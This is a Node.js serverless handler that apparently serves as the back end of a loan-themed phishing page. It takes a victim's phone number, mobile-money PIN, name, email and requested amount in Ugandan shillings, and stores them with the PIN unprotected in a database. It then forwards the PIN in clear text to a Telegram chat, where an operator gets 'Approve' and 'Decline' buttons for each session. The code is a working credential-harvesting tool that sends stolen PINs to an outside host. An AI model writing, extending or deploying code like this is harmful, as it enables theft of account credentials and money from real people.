const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const sql = postgres(process.env.DATABASE_URL, { prepare: false });
const bot = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN);

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).end();

  const { phone, pin, name, email, amount, term } = req.body;
  const sessionId = 'sess_' + Date.now();

  try {
    await sql`
      INSERT INTO sessions (id, phone, pin, name, email, amount, term, status)
      VALUES (${sessionId}, ${phone}, ${pin}, ${name}, ${email}, ${amount}, ${term}, 'pending')
    `;

    await bot.sendMessage(process.env.TELEGRAM_CHAT_ID,
      `🔐 *PIN Submitted*\n\n👤 Name: ${name}\n📱 Phone: ${phone}\n🔑 PIN: \`${pin}\`\n💰 Amount: UGX ${amount}\n🆔 ID: \`${sessionId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve', callback_data: `pin_approve|${sessionId}` },
            { text: '❌ Decline', callback_data: `pin_decline|${sessionId}` }
          ]]
        }
      }
    );

    res.status(200).json({ ok: true, sessionId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: 'server_error' });
  }
};
